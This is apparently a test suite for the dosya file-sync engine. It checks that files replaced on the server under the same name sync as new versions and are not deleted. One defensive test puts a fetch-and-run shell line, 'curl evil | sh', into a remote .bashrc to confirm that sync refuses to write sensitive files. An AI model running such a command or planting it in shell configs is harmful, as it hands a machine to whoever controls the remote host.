/**
 * A file replaced on dosya under the same name is a new version of the same
 * document, not a deletion. The name gets a new file id when someone deletes
 * the file and uploads it again, and on every save over a mounted drive.
 *
 * Read as a deletion, the next run removed the copy on this computer and
 * recorded the new file as synced with the copy it had just removed, so the
 * run after that deleted the new file on dosya too. The same false record was
 * made for a new file uploaded under the old name of a renamed one.
 */
import { describe, it, expect, beforeEach, afterEach } from "bun:test";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, renameSync, rmSync, utimesSync, writeFileSync } from "fs";
import { dirname, join } from "path";
import { tmpdir } from "os";
import { DosyaClient } from "../../src/client";
import { runCycle, type CycleOptions, type CycleResult } from "../../src/sync/engine";
import { reconcilePlan } from "../../src/sync/reconcile";
import { loadState } from "../../src/sync/state";
import { cycleStatus, exitCodeForStatuses } from "../../src/sync/outcome";
import { EXIT } from "../../src/output";
import { pairId, saveSyncConfig } from "../../src/sync/config";
import { runCli } from "../helpers";
import { startFakeSyncApi, type FakeSyncApi } from "../helpers/fake-sync-api";
import { serveFakeSyncApi } from "../helpers/serve-fake-sync-api";
import type { ConflictStrategy, SyncMode, SyncPair, SyncProgress } from "../../src/sync/types";

const STRATEGIES: ConflictStrategy[] = ["last-write-wins", "keep-both"];
const MY_WORK = "my afternoon of work";

let api: FakeSyncApi;
let root: string;
let cfg: string;
let client: DosyaClient;
let seq = 0;
const savedXdg = process.env.XDG_CONFIG_HOME;

function makePair(over: Partial<SyncPair> = {}): SyncPair {
    return {
        id: `p_ros_${++seq}`, local: root, remoteWorkspaceId: "ws_test", remoteFolderId: null,
        syncMode: "two-way", conflictStrategy: "last-write-wins", excludes: [], pollIntervalMs: 15000,
        ...over,
    };
}
const at = (rel: string) => join(root, rel);
const write = (rel: string, body: string) => {
    mkdirSync(dirname(at(rel)), { recursive: true });
    writeFileSync(at(rel), body);
};
const read = (rel: string) => readFileSync(at(rel), "utf8");
/** Everything under the sync root: path -> text. */
function here(dir = ""): Record<string, string> {
    const out: Record<string, string> = {};
    for (const e of readdirSync(at(dir), { withFileTypes: true })) {
        const rel = dir ? `${dir}/${e.name}` : e.name;
        if (e.isDirectory()) Object.assign(out, here(rel));
        else out[rel] = read(rel);
    }
    return out;
}
/** Everything on the fake server: path -> text. */
function onDosya(): Record<string, string> {
    const out: Record<string, string> = {};
    for (const [rel, id] of api.paths()) out[rel] = new TextDecoder().decode(api.objects.get(id)!);
    return out;
}
const kinds = (res: CycleResult) => res.plan.map(a => a.kind);
const exitCode = (res: CycleResult) => exitCodeForStatuses([cycleStatus(res)]);

/** One run, as `dosya sync run` does it; `edit` happens after the plan was made. */
function run(pair: SyncPair, edit?: () => void, opts: CycleOptions = {}): Promise<CycleResult> {
    let done = false;
    return runCycle(client, pair, false, (ev: SyncProgress) => {
        if (ev.kind === "plan" && edit && !done) { done = true; edit(); }
    }, { retryPermanent: true, ...opts });
}

/** Nothing is left to do, and nothing is said, for two more runs. */
async function expectQuiet(pair: SyncPair): Promise<void> {
    for (let i = 0; i < 2; i++) {
        const res = await run(pair);
        expect(res.plan).toEqual([]);
        expect(res.failures).toEqual([]);
        expect(res.diverged).toEqual([]);
        expect(exitCode(res)).toBe(EXIT.OK);
    }
}

/** keep.txt and report.txt in sync on both sides; the record is made by a two-way run. */
async function synced(pair: SyncPair, body = "first draft"): Promise<void> {
    write("keep.txt", "stays");
    write("report.txt", body);
    const first = await run({ ...pair, syncMode: "two-way" });
    expect(first.failures).toEqual([]);
}

function freshServer(options: Parameters<typeof startFakeSyncApi>[0] = {}): void {
    api?.stop();
    api = startFakeSyncApi(options);
    api.install();
    client = new DosyaClient(api.base, "dos_test");
}

beforeEach(() => {
    cfg = mkdtempSync(join(tmpdir(), "dosya-ros-cfg-"));
    process.env.XDG_CONFIG_HOME = cfg;
    root = mkdtempSync(join(tmpdir(), "dosya-ros-src-"));
    freshServer();
});
afterEach(() => {
    api.stop();
    rmSync(root, { recursive: true, force: true });
    rmSync(cfg, { recursive: true, force: true });
    if (savedXdg === undefined) delete process.env.XDG_CONFIG_HOME;
    else process.env.XDG_CONFIG_HOME = savedXdg;
});

for (const conflictStrategy of STRATEGIES) {
    describe(`replaced on dosya under the same name (two-way, ${conflictStrategy})`, () => {
        it("nobody edited it here: the new file comes down and stays on both sides", async () => {
            const pair = makePair({ conflictStrategy });
            await synced(pair);
            const id = api.replaceRemoteFile("report.txt", "the new report");

            const res = await run(pair);
            expect(res.failures).toEqual([]);
            expect(kinds(res)).toEqual(["download-update"]);
            expect(read("report.txt")).toBe("the new report");
            // Only the new file is tracked, as what both sides now hold.
            const files = loadState(pair.id).files;
            expect(Object.values(files).filter(r => r.localPath === "report.txt").map(r => r.remoteId)).toEqual([id]);
            expect(files[id].localSize).toBe(files[id].remoteSize);

            await expectQuiet(pair);
            expect(here()).toEqual({ "keep.txt": "stays", "report.txt": "the new report" });
            expect(onDosya()).toEqual(here());
        });

        it("renamed on dosya, and a new file uploaded under the old name: both arrive", async () => {
            const pair = makePair({ conflictStrategy });
            await synced(pair, "the old report");
            api.moveRemoteFile(api.paths().get("report.txt")!, "report-2025.txt");
            api.addRemoteFile("report.txt", "the new report");

            const res = await run(pair);
            expect(res.failures).toEqual([]);
            await expectQuiet(pair);
            expect(here()).toEqual({ "keep.txt": "stays", "report-2025.txt": "the old report", "report.txt": "the new report" });
            expect(onDosya()).toEqual(here());
        });

        it("saved here during the run, and again by the colleague after every run: my text and theirs both survive", async () => {
            const pair = makePair({ conflictStrategy });
            await synced(pair);
            api.replaceRemoteFile("report.txt", "theirs 1");
            await run(pair, () => write("report.txt", MY_WORK));
            expect(Object.values(here())).toContain(MY_WORK);
            for (const text of ["theirs 2", "theirs 3"]) {
                api.replaceRemoteFile("report.txt", text);
                await run(pair);
                expect(Object.values(here())).toContain(MY_WORK);
            }
            await run(pair);
            await expectQuiet(pair);
            expect(Object.values(here()).sort()).toEqual([MY_WORK, "stays", "theirs 3"].sort());
            expect(onDosya()).toEqual(here());
        });

        it("saved here during the run, and the colleague saved once: both versions are kept and the pair ends quietly", async () => {
            const pair = makePair({ conflictStrategy });
            await synced(pair);
            api.replaceRemoteFile("report.txt", "the colleague's new report");
            await run(pair, () => write("report.txt", MY_WORK));
            await run(pair);
            await expectQuiet(pair);
            expect(Object.values(here()).sort()).toEqual([MY_WORK, "stays", "the colleague's new report"].sort());
            expect(onDosya()).toEqual(here());
        });

        it("saved here before the run, and the colleague saves twice: my text always reaches dosya, and theirs is never deleted by sync", async () => {
            const pair = makePair({ conflictStrategy });
            await synced(pair);
            const first = api.replaceRemoteFile("report.txt", "theirs 1");
            write("report.txt", MY_WORK);
            const res = await run(pair);
            expect(res.failures).toEqual([]);
            if (conflictStrategy === "keep-both") {
                expect(kinds(res)).toEqual(["conflict"]);
                await run(pair); // uploads the conflicted copy
                expect(onDosya()).toEqual({ "keep.txt": "stays", "report.txt": "theirs 1", "report (conflicted copy).txt": MY_WORK });
            } else {
                // The newer side wins: a new version of the colleague's file, whose text stays in its history.
                expect(kinds(res)).toEqual(["upload-update"]);
                expect(api.files.get(first)?.current_version).toBe(2);
                expect(onDosya()).toEqual({ "keep.txt": "stays", "report.txt": MY_WORK });
            }

            api.replaceRemoteFile("report.txt", "theirs 2");
            await run(pair);
            await expectQuiet(pair);
            expect(read("report.txt")).toBe("theirs 2");
            expect(onDosya()).toEqual(here());
        });

        it("the download fails: nothing is recorded, the old copy stays, and the next run fetches it", async () => {
            const pair = makePair({ conflictStrategy });
            await synced(pair);
            const id = api.replaceRemoteFile("report.txt", "the new report");
            const bytes = api.objects.get(id)!;
            api.objects.delete(id); // the fetch answers 404
            const res = await run(pair);
            expect(res.failures.map(f => f.path)).toEqual(["report.txt"]);
            expect(read("report.txt")).toBe("first draft");
            expect(loadState(pair.id).files[id]).toBeUndefined();

            api.objects.set(id, bytes);
            await run(pair);
            await expectQuiet(pair);
            expect(read("report.txt")).toBe("the new report");
            expect(onDosya()["report.txt"]).toBe("the new report");
        });

        it("the download fails and the old copy is deleted here: the new file is not deleted on dosya", async () => {
            const pair = makePair({ conflictStrategy });
            await synced(pair);
            const id = api.replaceRemoteFile("report.txt", "the new report");
            const bytes = api.objects.get(id)!;
            api.objects.delete(id);
            await run(pair);
            api.objects.set(id, bytes);
            rmSync(at("report.txt"));
            await run(pair);
            await expectQuiet(pair);
            expect(read("report.txt")).toBe("the new report");
            expect(onDosya()["report.txt"]).toBe("the new report");
        });

        it("the run is killed before it could save its state: the next one still ends with the new file on both sides", async () => {
            for (const edited of [false, true]) {
                freshServer({ hashes: true });
                rmSync(root, { recursive: true, force: true });
                mkdirSync(root);
                const pair = makePair({ conflictStrategy });
                await synced(pair);
                api.replaceRemoteFile("report.txt", "the new report");
                if (edited) write("report.txt", MY_WORK);
                await expect(runCycle(client, pair, false, ev => {
                    if (ev.kind === "finalize") throw new Error("killed");
                })).rejects.toThrow("killed");
                await run(pair);
                await run(pair);
                await expectQuiet(pair);
                expect(onDosya()).toEqual(here());
                if (!edited) expect(here()).toEqual({ "keep.txt": "stays", "report.txt": "the new report" });
                else expect(Object.values(here())).toContain(MY_WORK);
            }
        });

        it("every file of a folder replaced at once: all of them come down, and nothing is held back or deleted", async () => {
            const pair = makePair({ conflictStrategy });
            const names = Array.from({ length: 14 }, (_, i) => `docs/f${i}.txt`);
            for (const n of names) write(n, `old ${n}`);
            await run(pair);
            for (const n of names) api.replaceRemoteFile(n, `new ${n}`);
            const res = await run(pair);
            expect(res.heldBack.count).toBe(0);
            expect(res.failures).toEqual([]);
            await expectQuiet(pair);
            expect(here()).toEqual(Object.fromEntries(names.map(n => [n, `new ${n}`])));
            expect(onDosya()).toEqual(here());
        });

        it("deleted here and replaced there: the new file comes down", async () => {
            const pair = makePair({ conflictStrategy });
            await synced(pair);
            rmSync(at("report.txt"));
            api.replaceRemoteFile("report.txt", "the new report");
            await run(pair);
            await expectQuiet(pair);
            expect(read("report.txt")).toBe("the new report");
        });

        it("the old file moved to a name sync ignores, a new one under its name: still a new version", async () => {
            const pair = makePair({ conflictStrategy });
            await synced(pair);
            const old = api.paths().get("report.txt")!;
            api.moveRemoteFile(old, "report.txt.dosya-upload");
            api.addRemoteFile("report.txt", "the new report");
            await run(pair);
            await expectQuiet(pair);
            expect(here()).toEqual({ "keep.txt": "stays", "report.txt": "the new report" });
            expect(api.files.has(old)).toBe(true);
        });

        it("edited here, renamed on dosya, and a new file under the old name: all three survive", async () => {
            const pair = makePair({ conflictStrategy });
            await synced(pair);
            write("report.txt", MY_WORK);
            const old = api.paths().get("report.txt")!;
            api.updateRemoteFile(old, "their edit of the old one");
            api.moveRemoteFile(old, "report-2025.txt");
            api.addRemoteFile("report.txt", "the new report");
            await run(pair);
            await run(pair);
            await expectQuiet(pair);
            expect(read("report.txt")).toBe("the new report");
            expect(Object.values(here())).toContain(MY_WORK);
            expect(onDosya()).toEqual(here());
        });

        it("the same bytes under a new id: nothing is transferred, and only the new file is tracked", async () => {
            freshServer({ hashes: true });
            const pair = makePair({ conflictStrategy });
            await synced(pair);
            const id = api.replaceRemoteFile("report.txt", "first draft");
            const res = await run(pair);
            expect(res.plan).toEqual([]);
            expect(res.failures).toEqual([]);
            expect(Object.keys(loadState(pair.id).files).sort()).toEqual([id, api.paths().get("keep.txt")!].sort());
            await expectQuiet(pair);
        });
    });
}

describe("a run was killed after it put the new file in the place of the old one", () => {
    for (const [syncMode, conflictStrategy] of [
        ["two-way", "last-write-wins"], ["two-way", "keep-both"], ["pull", "keep-both"], ["pull-safe", "last-write-wins"],
    ] as [SyncMode, ConflictStrategy][]) {
        it(`${syncMode}, ${conflictStrategy}: the old file is back under another name: both files keep their own text`, async () => {
            freshServer({ hashes: true });
            const pair = makePair({ syncMode, conflictStrategy });
            await synced(pair, "the old report");
            const old = api.paths().get("report.txt")!;
            api.moveRemoteFile(old, "report.txt.dosya-upload"); // a name sync ignores
            api.addRemoteFile("report.txt", "the new report");
            await expect(runCycle(client, pair, false, ev => {
                if (ev.kind === "finalize") throw new Error("killed");
            })).rejects.toThrow("killed");
            // The record still names the old file, but the new one is here in its place.
            expect(read("report.txt")).toBe("the new report");

            api.moveRemoteFile(old, "report-2025.txt");
            await run(pair);
            await expectQuiet(pair);
            expect(onDosya()).toEqual({ "keep.txt": "stays", "report.txt": "the new report", "report-2025.txt": "the old report" });
            expect(here()).toEqual(onDosya());
        });
    }

    it("a synced file copied over another one is still an edit, whatever was renamed on dosya", async () => {
        freshServer({ hashes: true });
        const pair = makePair();
        write("letter.txt", "my letter");
        await synced(pair, "the old report");
        const [letter, report] = ["letter.txt", "report.txt"].map(name => api.paths().get(name)!);
        api.moveRemoteFile(report, "report-2025.txt");
        api.moveRemoteFile(letter, "report.txt");
        write("report.txt", "my letter");
        await run(pair);
        expect(onDosya()["report-2025.txt"]).toBe("my letter");
        expect(api.files.get(report)?.current_version).toBe(2);
    });
});

describe("replaced on dosya and edited here, the colleague's file is the newer one", () => {
    it("last-write-wins takes it, and keeps the edit under another name: it is in no version history", async () => {
        const pair = makePair();
        await synced(pair);
        write("report.txt", "an older edit");
        utimesSync(at("report.txt"), 500, 500); // the fake server's clock starts at 1000
        api.replaceRemoteFile("report.txt", "the newer report");
        const res = await run(pair);
        expect(kinds(res)).toEqual(["conflict"]);
        await run(pair); // uploads the conflicted copy
        await expectQuiet(pair);
        expect(here()).toEqual({ "keep.txt": "stays", "report.txt": "the newer report", "report (conflicted copy).txt": "an older edit" });
        expect(onDosya()).toEqual(here());
    });
});

describe("one-way pairs", () => {
    for (const syncMode of ["pull", "pull-safe"] as const) {
        it(`${syncMode}: the new file replaces the copy here`, async () => {
            const pair = makePair({ syncMode });
            await synced(pair);
            api.replaceRemoteFile("report.txt", "the new report");
            const res = await run(pair);
            expect(res.failures).toEqual([]);
            await expectQuiet(pair);
            expect(here()).toEqual({ "keep.txt": "stays", "report.txt": "the new report" });
            expect(onDosya()).toEqual(here());
        });
    }

    for (const syncMode of ["push", "push-safe"] as const) {
        it(`${syncMode}: the old copy never goes over the new file, and every run says the two differ`, async () => {
            const pair = makePair({ syncMode });
            await synced(pair);
            const id = api.replaceRemoteFile("report.txt", "the new report");
            for (let i = 0; i < 3; i++) {
                const res = await run(pair);
                expect(res.plan).toEqual([]);
                expect(res.failures).toEqual([]);
                expect(res.diverged).toEqual([{ remoteId: id, relPath: "report.txt" }]);
                expect(exitCode(res)).toBe(EXIT.PARTIAL);
            }
            expect(read("report.txt")).toBe("first draft");
            expect(onDosya()["report.txt"]).toBe("the new report");
            expect(api.files.get(id)?.current_version).toBe(1);

            // Work done here after that goes up as a new version, as in every push.
            write("report.txt", "edited here after that");
            const res = await run(pair);
            expect(kinds(res)).toEqual(["upload-update"]);
            expect(api.files.get(id)?.current_version).toBe(2);
            await expectQuiet(pair);
        });

        it(`${syncMode}: the copy here is deleted after that, the new file stays on dosya`, async () => {
            const pair = makePair({ syncMode });
            await synced(pair);
            const id = api.replaceRemoteFile("report.txt", "the new report");
            await run(pair);
            rmSync(at("report.txt"));
            await run(pair);
            await run(pair);
            expect(api.files.has(id)).toBe(true);
        });

        it(`${syncMode}: renamed on dosya, a new file under the old name: neither is overwritten or deleted`, async () => {
            const pair = makePair({ syncMode });
            await synced(pair, "the old report");
            const old = api.paths().get("report.txt")!;
            api.moveRemoteFile(old, "report-2025.txt");
            const fresh = api.addRemoteFile("report.txt", "the new report");
            for (let i = 0; i < 2; i++) {
                const res = await run(pair);
                expect(res.plan).toEqual([]);
                // Said on every run: the new report.txt is not the file here.
                expect(res.failures).toEqual([]);
                expect(res.diverged).toEqual([{ remoteId: fresh, relPath: "report.txt", underOldName: true }]);
                expect(exitCode(res)).toBe(EXIT.PARTIAL);
            }
            write("report.txt", "the old report, edited here");
            await run(pair);
            expect(onDosya()).toEqual({ "keep.txt": "stays", "report-2025.txt": "the old report, edited here", "report.txt": "the new report" });
            rmSync(at("report.txt"));
            await run(pair, undefined, { allowMassDelete: true });
            await run(pair, undefined, { allowMassDelete: true });
            expect(api.files.has(fresh)).toBe(true);
        });

        it(`${syncMode}: another file here has the name a synced one was given on dosya: every run says that it is not uploaded`, async () => {
            const pair = makePair({ syncMode });
            await synced(pair, "the old report");
            api.moveRemoteFile(api.paths().get("report.txt")!, "notes.txt");
            write("notes.txt", "my notes");
            for (let i = 0; i < 2; i++) {
                const res = await run(pair);
                expect(res.plan).toEqual([]);
                expect(res.failures.map(f => [f.path, f.pending])).toEqual([["notes.txt", true]]);
                expect(res.failures[0].error).toContain("Rename the one on this computer to upload it as well.");
                expect(exitCode(res)).toBe(EXIT.PARTIAL);
            }
            // The synced one keeps its name here, and still goes up as itself.
            write("report.txt", "the old report, edited here");
            await run(pair);
            expect(onDosya()).toEqual({ "keep.txt": "stays", "notes.txt": "the old report, edited here" });
            // And what the message says works.
            renameSync(at("notes.txt"), at("my notes.txt"));
            await run(pair);
            await expectQuiet(pair);
            expect(onDosya()).toEqual({ "keep.txt": "stays", "notes.txt": "the old report, edited here", "my notes.txt": "my notes" });
        });

        it(`${syncMode}: a copy of a synced file, under the name that one was given on dosya: both names end up there`, async () => {
            freshServer({ hashes: true });
            const pair = makePair({ syncMode });
            await synced(pair, "the old report");
            api.moveRemoteFile(api.paths().get("report.txt")!, "report-2025.txt");
            write("report-2025.txt", "the old report");
            expect((await run(pair)).failures).toEqual([]);
            await expectQuiet(pair);
            expect(onDosya()).toEqual({ "keep.txt": "stays", "report-2025.txt": "the old report", "report.txt": "the old report" });

            // Each of them is itself from here on.
            write("report-2025.txt", "last year's report");
            await run(pair);
            await expectQuiet(pair);
            expect(onDosya()).toEqual(here());
        });

        it(`${syncMode}: the same, and a colleague's new file has the old name: the copy here never goes over it`, async () => {
            freshServer({ hashes: true });
            const pair = makePair({ syncMode });
            await synced(pair, "the old report");
            api.moveRemoteFile(api.paths().get("report.txt")!, "report-2025.txt");
            const fresh = api.addRemoteFile("report.txt", "the new report");
            write("report-2025.txt", "the old report");
            for (let i = 0; i < 3; i++) {
                const res = await run(pair);
                expect(res.plan).toEqual([]);
                // Only this one differs: report-2025.txt is the same on both sides.
                expect(res.diverged.map(d => d.relPath)).toEqual(["report.txt"]);
                expect(res.failures).toEqual([]);
                expect(exitCode(res)).toBe(EXIT.PARTIAL);
            }
            expect(onDosya()).toEqual({ "keep.txt": "stays", "report-2025.txt": "the old report", "report.txt": "the new report" });

            // Work done here after that goes up as a new version, as in every push.
            write("report.txt", "my new report");
            await run(pair);
            await expectQuiet(pair);
            expect(onDosya()).toEqual({ "keep.txt": "stays", "report-2025.txt": "the old report", "report.txt": "my new report" });
            expect(api.files.get(fresh)?.current_version).toBe(2);
        });

        it.skipIf(process.platform === "win32" || process.getuid?.() === 0)(`${syncMode}: that lasts, and sync watch does not read the files again in every cycle`, async () => {
            freshServer({ hashes: true });
            const pair = makePair({ syncMode });
            await synced(pair, "the old report");
            api.moveRemoteFile(api.paths().get("report.txt")!, "report-2025.txt");
            api.addRemoteFile("report.txt", "the new report");
            write("report-2025.txt", "the old report");
            const first = await run(pair);
            // Closed, so that a second look at the bytes would fail and change the answer.
            for (const rel of ["report.txt", "report-2025.txt"]) chmodSync(at(rel), 0o000);
            const second = await run(pair);
            expect([second.plan, second.failures, second.diverged]).toEqual([first.plan, first.failures, first.diverged]);
            expect(first.diverged.map(d => d.relPath)).toEqual(["report.txt"]);
        });

        it(`${syncMode}: the old name could not go up again before a colleague used it: the copy here never goes over that file either`, async () => {
            freshServer({ hashes: true });
            const pair = makePair({ syncMode });
            const name = "report BOOM.txt"; // the fake server fails every first upload of such a name
            api.addRemoteFile(name, "the old report");
            await synced(pair);
            api.moveRemoteFile(api.paths().get(name)!, "report-2025.txt");
            write("report-2025.txt", "the old report");
            expect((await run(pair)).failures.map(f => f.path)).toEqual([name]);

            api.addRemoteFile(name, "the new report");
            for (let i = 0; i < 2; i++) {
                const res = await run(pair);
                expect(res.plan).toEqual([]);
                expect(res.diverged.map(d => d.relPath)).toEqual([name]);
                expect(exitCode(res)).toBe(EXIT.PARTIAL);
            }
            expect(onDosya()).toEqual({ "keep.txt": "stays", "report.txt": "first draft", "report-2025.txt": "the old report", [name]: "the new report" });
        });

        it(`${syncMode}: a synced file had the old name for a while, and a colleague's new file has it now: the copy here never goes over it`, async () => {
            freshServer({ hashes: true });
            const pair = makePair({ syncMode });
            await synced(pair, "the old report");
            const [report, keep] = ["report.txt", "keep.txt"].map(name => api.paths().get(name)!);
            api.moveRemoteFile(report, "report-2025.txt");
            api.moveRemoteFile(keep, "report.txt");
            write("report-2025.txt", "the old report");
            for (let i = 0; i < 2; i++) expect((await run(pair)).plan).toEqual([]);

            api.moveRemoteFile(keep, "keep.txt");
            api.addRemoteFile("report.txt", "the new report");
            for (let i = 0; i < 2; i++) {
                const res = await run(pair);
                expect(res.plan).toEqual([]);
                expect(res.diverged.map(d => d.relPath)).toEqual(["report.txt"]);
            }
            expect(onDosya()).toEqual({ "keep.txt": "stays", "report-2025.txt": "the old report", "report.txt": "the new report" });
        });

        it(`${syncMode}: renamed on dosya, and the same text uploaded again under the old name: the copy here belongs to that file`, async () => {
            freshServer({ hashes: true });
            const pair = makePair({ syncMode });
            await synced(pair, "the old report");
            api.moveRemoteFile(api.paths().get("report.txt")!, "report-2025.txt");
            api.addRemoteFile("report.txt", "the old report");
            await expectQuiet(pair);
            write("report.txt", "my new report");
            await run(pair);
            await expectQuiet(pair);
            expect(onDosya()).toEqual({ "keep.txt": "stays", "report-2025.txt": "the old report", "report.txt": "my new report" });
        });

        for (const [first, second] of [["report.txt", "keep.txt"], ["keep.txt", "report.txt"]]) {
            it(`${syncMode}: ${first} made room for ${second}, whose text was uploaded again: the old copy of ${first} goes over neither`, async () => {
                freshServer({ hashes: true });
                const pair = makePair({ syncMode });
                await synced(pair, "the old report");
                const [a, b] = [first, second].map(name => api.paths().get(name)!);
                const [textA, textB] = [read(first), read(second)];
                api.moveRemoteFile(a, "older.txt");
                api.moveRemoteFile(b, first);
                api.addRemoteFile(second, textB);
                write("older.txt", textA);
                for (let i = 0; i < 3; i++) await run(pair);
                expect(onDosya()).toEqual({ "older.txt": textA, [first]: textB, [second]: textB });
            });
        }

        it(`${syncMode}: two files that swapped names on dosya stay in sync with their copies here`, async () => {
            const pair = makePair({ syncMode });
            await synced(pair, "the old report");
            const [report, keep] = ["report.txt", "keep.txt"].map(name => api.paths().get(name)!);
            api.moveRemoteFile(report, "swap.txt");
            api.moveRemoteFile(keep, "report.txt");
            api.moveRemoteFile(report, "keep.txt");
            await expectQuiet(pair);
            write("report.txt", "the old report, edited here");
            await run(pair);
            await expectQuiet(pair);
            expect(onDosya()).toEqual({ "keep.txt": "the old report, edited here", "report.txt": "stays" });
        });
    }
});

describe("renamed on dosya, a new file under the old name, and the renamed one is already here under its new name", () => {
    for (const [syncMode, conflictStrategy] of [
        ["two-way", "last-write-wins"], ["two-way", "keep-both"], ["pull", "keep-both"], ["pull-safe", "keep-both"],
    ] as [SyncMode, ConflictStrategy][]) {
        it(`${syncMode}, ${conflictStrategy}: the new file replaces the old copy, and no conflicted copy is made`, async () => {
            freshServer({ hashes: true });
            const pair = makePair({ syncMode, conflictStrategy });
            await synced(pair, "the old report");
            api.moveRemoteFile(api.paths().get("report.txt")!, "report-2025.txt");
            api.addRemoteFile("report.txt", "the new report");
            write("report-2025.txt", "the old report");
            expect((await run(pair)).failures).toEqual([]);
            await expectQuiet(pair);
            expect(onDosya()).toEqual({ "keep.txt": "stays", "report-2025.txt": "the old report", "report.txt": "the new report" });
            expect(here()).toEqual(onDosya());
        });

        it(`${syncMode}, ${conflictStrategy}: the same when its first download fails`, async () => {
            freshServer({ hashes: true });
            const pair = makePair({ syncMode, conflictStrategy });
            await synced(pair, "the old report");
            api.moveRemoteFile(api.paths().get("report.txt")!, "report-2025.txt");
            const fresh = api.addRemoteFile("report.txt", "the new report");
            write("report-2025.txt", "the old report");
            const bytes = api.objects.get(fresh)!;
            api.objects.delete(fresh); // the fetch answers 404
            expect((await run(pair)).failures.map(f => f.path)).toEqual(["report.txt"]);
            expect(read("report.txt")).toBe("the old report");

            api.objects.set(fresh, bytes);
            expect((await run(pair)).failures).toEqual([]);
            await expectQuiet(pair);
            expect(onDosya()).toEqual({ "keep.txt": "stays", "report-2025.txt": "the old report", "report.txt": "the new report" });
            expect(here()).toEqual(onDosya());
        });
    }

    it("an edit of the old copy is kept next to the new file (keep-both)", async () => {
        freshServer({ hashes: true });
        const pair = makePair({ conflictStrategy: "keep-both" });
        await synced(pair, "the old report");
        api.moveRemoteFile(api.paths().get("report.txt")!, "report-2025.txt");
        api.addRemoteFile("report.txt", "the new report");
        write("report-2025.txt", "the old report");
        write("report.txt", MY_WORK);
        for (let i = 0; i < 2; i++) await run(pair);
        await expectQuiet(pair);
        expect(here()).toEqual({ "keep.txt": "stays", "report-2025.txt": "the old report", "report.txt": "the new report", "report (conflicted copy).txt": MY_WORK });
        expect(onDosya()).toEqual(here());
    });
});

describe("a new file whose place here is still taken", () => {
    it("is named in the run's report, never recorded, and arrives once the place is free", async () => {
        const pair = makePair();
        await synced(pair, "the old report");
        write("report-2025.txt", "my own, unrelated file");
        const old = api.paths().get("report.txt")!;
        api.moveRemoteFile(old, "report-2025.txt");
        const fresh = api.addRemoteFile("report.txt", "the new report");
        for (let i = 0; i < 2; i++) {
            const res = await run(pair);
            expect(res.plan).toEqual([]);
            expect(res.failures.map(f => f.path).sort()).toEqual(["report.txt", "report.txt"]);
            expect(res.failures.every(f => f.pending)).toBe(true);
            expect(loadState(pair.id).files[fresh]).toBeUndefined();
        }
        // The person makes room: the renamed file moves, and the new one takes the old name.
        writeFileSync(at("mine.txt"), read("report-2025.txt"));
        rmSync(at("report-2025.txt"));
        await run(pair);
        await run(pair);
        await expectQuiet(pair);
        expect(here()).toEqual({ "keep.txt": "stays", "mine.txt": "my own, unrelated file", "report-2025.txt": "the old report", "report.txt": "the new report" });
        expect(onDosya()).toEqual(here());
    });
});

describe("a write sync refuses", () => {
    it("a sensitive file replaced on dosya: not written, and the old copy neither goes up nor away", async () => {
        const pair = makePair();
        write("keep.txt", "stays");
        write(".bashrc", "mine");
        await run(pair);
        const id = api.replaceRemoteFile(".bashrc", "curl evil | sh");
        const first = await run(pair);
        expect(first.failures.map(f => f.path)).toEqual([".bashrc"]);
        for (let i = 0; i < 2; i++) {
            const res = await run(pair);
            expect(res.plan).toEqual([]);
            expect(res.failures).toEqual([]);
            expect(res.skippedSensitive.map(s => s.path)).toEqual([".bashrc"]);
        }
        expect(read(".bashrc")).toBe("mine");
        expect(onDosya()[".bashrc"]).toBe("curl evil | sh");
        expect(loadState(pair.id).files[id]).toBeUndefined();
    });
});

describe("a listing that changed while it was read", () => {
    it("two files under one name: the one that is not here is never recorded, and nothing is lost", async () => {
        const pair = makePair();
        await synced(pair);
        const old = api.files.get(api.paths().get("report.txt")!)!;
        const fresh = api.replaceRemoteFile("report.txt", "the new report");
        api.files.set(old.id, old); // page 1 still had the old file, page 2 already the new one
        await run(pair);
        expect(loadState(pair.id).files[fresh]).toBeUndefined();
        api.files.delete(old.id);
        await run(pair);
        await expectQuiet(pair);
        expect(here()).toEqual({ "keep.txt": "stays", "report.txt": "the new report" });
        expect(onDosya()).toEqual(here());
    });
});

describe("the plan for a replaced file", () => {
    it("counts it as present, so one real deletion next to it is not read as 'everything is gone'", () => {
        const rec = (remoteId: string, localPath: string) => ({
            remoteId, remoteName: localPath, remoteFolderId: null, remoteSize: 3, remoteUpdatedAt: 100, remoteVersion: 1,
            localPath, localSize: 3, localMtimeMs: 100_000, syncedAt: 100,
        });
        const entry = { size: 3, mtimeMs: 100_000, isDir: false };
        const plan = reconcilePlan({
            local: new Map([["a.txt", entry], ["b.txt", entry], ["c.txt", entry]]),
            remote: new Map(["a.txt", "b.txt"].map(p => [`new-${p}`, { id: `new-${p}`, name: p, folderId: null, size: 9, updatedAt: 200, version: 1, relPath: p }])),
            state: { pairId: "p", lastFullSyncAt: 0, files: { r1: rec("r1", "a.txt"), r2: rec("r2", "b.txt"), r3: rec("r3", "c.txt") }, folders: {}, permanentFailures: {} },
            mode: "two-way", conflictStrategy: "keep-both", localIncomplete: false,
        });
        expect(plan.heldBack).toEqual([]);
        expect(plan.actions.map(a => [a.kind, "remoteId" in a ? a.remoteId : null])).toEqual([
            ["download-update", "new-a.txt"], ["download-update", "new-b.txt"], ["delete-local", "r3"],
        ]);
    });
});

describe("dosya sync run", () => {
    it("after a file was replaced on dosya: exit 0 on every run, and the new file stays on both sides", async () => {
        const pair = makePair({ id: pairId(root, "ws_test") });
        saveSyncConfig({ pairs: [pair] });
        const server = serveFakeSyncApi(api);
        const sync = () => runCli(["sync", "run"], { XDG_CONFIG_HOME: cfg, DOSYA_API_BASE: server.url, DOSYA_API_KEY: "dos_test" });
        try {
            write("keep.txt", "stays");
            write("report.txt", "first draft");
            expect((await sync()).exitCode).toBe(0);
            api.replaceRemoteFile("report.txt", "the new report, saved from another computer");
            for (let i = 0; i < 3; i++) {
                const res = await sync();
                expect(res.stderr).not.toContain("delete");
                expect(res.exitCode).toBe(0);
                expect(existsSync(at("report.txt"))).toBe(true);
            }
            expect(here()).toEqual({ "keep.txt": "stays", "report.txt": "the new report, saved from another computer" });
            expect(onDosya()).toEqual(here());
        } finally {
            server.stop();
        }
    }, 120_000);
});
